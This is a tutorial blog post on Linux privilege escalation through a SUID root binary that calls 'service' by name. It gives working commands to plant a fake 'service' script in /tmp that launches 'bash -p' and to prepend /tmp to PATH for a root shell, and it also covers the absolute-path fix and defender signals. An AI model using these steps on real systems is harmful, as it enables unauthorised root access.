---
layout: post
title:  "SUID binaries and PATH hijacking"
description: "Find a SUID binary that calls a command by its name instead of its full path, then hijack PATH to run your own code as root."
date:   2025-09-23 09:00:00 +0000
categories: tutorials
tags: [privilege escalation, linux, oscp]
---

A SUID root binary that calls a helper program **by name** rather than by full path is one of the most satisfying Linux privilege escalations, because the fix and the exploit are the same one-line insight: if the program trusts `PATH`, you control `PATH`, so you control what it runs. This walks the whole chain on a deliberately vulnerable binary — find it, confirm it, exploit it, and see exactly why the fix works. Do this only on a machine you own.

## What SUID actually does

Normally a process runs with your privileges. A file with the **setuid** bit set runs with the privileges of its *owner* instead. When the owner is root, the program runs as root no matter who launches it — that is how `passwd` can edit `/etc/shadow` when you, an ordinary user, run it. The bit shows up as an `s` in the owner's execute slot:

```
-rwsr-xr-x 1 root root 16048 /usr/local/bin/webstatus
   ^
   s = setuid, runs as root
```

First enumeration step on any box: list every SUID binary and look for anything non-standard.

```
dev@web01$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/sudo
/usr/bin/passwd
/usr/bin/mount
...
/usr/local/bin/webstatus        <-- not a standard binary
```

The system ones (`sudo`, `passwd`, `mount`, `su`, `newgrp`…) are expected. A custom binary in `/usr/local/bin` or an admin's home is where the money is — someone wrote it, and custom code is where the mistakes live.

## Confirm the weakness without source

You rarely have the source, but you do not need it. `strings` dumps the readable text inside the binary, and a call to a command by bare name — with no leading `/` — is the giveaway:

```
dev@web01$ strings /usr/local/bin/webstatus
setuid
system
service apache2 status      <-- calls "service" by name, not /usr/sbin/service
```

There it is: the binary runs `system("service apache2 status")`, and `system()` resolves `service` through `PATH`. (The underlying C is simply `setuid(0); system("service apache2 status");`.) If you want proof of the resolution, `ltrace` or `strace` shows the lookup happening at runtime:

```
dev@web01$ strace -f -e execve /usr/local/bin/webstatus
execve("/usr/local/bin/webstatus", ...) = 0
execve("/bin/sh", ["sh","-c","service apache2 status"], ...) = 0
execve("/usr/sbin/service", ["service","apache2","status"], ...) = 0
```

It shells out, and the shell walks `PATH` to find `service`. If we get our own `service` earlier in `PATH`, the root process runs *our* code.

## Exploit: put your PATH first

Create a program called `service` that does whatever you want — here, launch a root shell — make it executable, and prepend its directory to `PATH` so it is found before the real one:

```
dev@web01$ cd /tmp
dev@web01$ printf '#!/bin/bash\n/bin/bash -p\n' > service
dev@web01$ chmod +x service
dev@web01$ PATH=/tmp:$PATH /usr/local/bin/webstatus
```

The SUID binary runs as root, calls `service`, finds *ours* first, and we are root. The `-p` on `bash` is essential — it tells bash **not** to drop the elevated privileges on startup, which it otherwise does for safety:

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

A subtlety worth internalising: if the vulnerable binary had called `system()` *without* a prior `setuid(0)`, the exploit would fail, because `/bin/sh` (dash) drops the SUID euid before running your command. That is why `strings` showing both `setuid` **and** a bare command name is the strong signal — the author raised privileges and then trusted `PATH`.

## Why the fix is the same idea

The correct version calls the helper by its **absolute path**:

```c
system("/usr/sbin/service apache2 status");   // not "service apache2 status"
```

Now `PATH` is never consulted, so your planted `service` is never found. Recompile with that one change and the exploit does nothing — the root process runs the real `/usr/sbin/service` every time:

```
dev@web01$ PATH=/tmp:$PATH /usr/local/bin/webstatus_fixed
apache2: unrecognized service       <-- ran the real one, ignored /tmp/service
```

Belt and braces for defenders: call externals by full path, scrub the environment in SUID code (reset `PATH`, `IFS`, `LD_*`), and prefer not to shell out at all — use `execve` with an explicit path over `system()`. And audit custom SUID binaries, because almost none of them need the bit in the first place.

## The wider pattern

PATH hijacking is one case of a bigger idea: **a privileged process that trusts something you can influence**. The influence might be `PATH` (this post), a writable script a root cron job runs ([next post](/posts/cron-tar-wildcard-injection/)), a relative library path (`LD_LIBRARY_PATH`, or an RPATH `$ORIGIN`), or a wildcard that expands into attacker-controlled filenames. Whenever you find root running *your* input, ask what part of it you control. Tools like `linpeas` and `pspy` surface these automatically, but knowing the mechanism is what lets you exploit the one they do not flag.

## What defenders see

New SUID binaries, and root processes spawning shells with unusual `PATH` values, are the host signals here. Baselining the SUID set and alerting on additions catches most real cases cheaply, and the GTFOBins project is a ready-made catalogue of which standard binaries become dangerous once they carry the bit — worth checking your estate against.
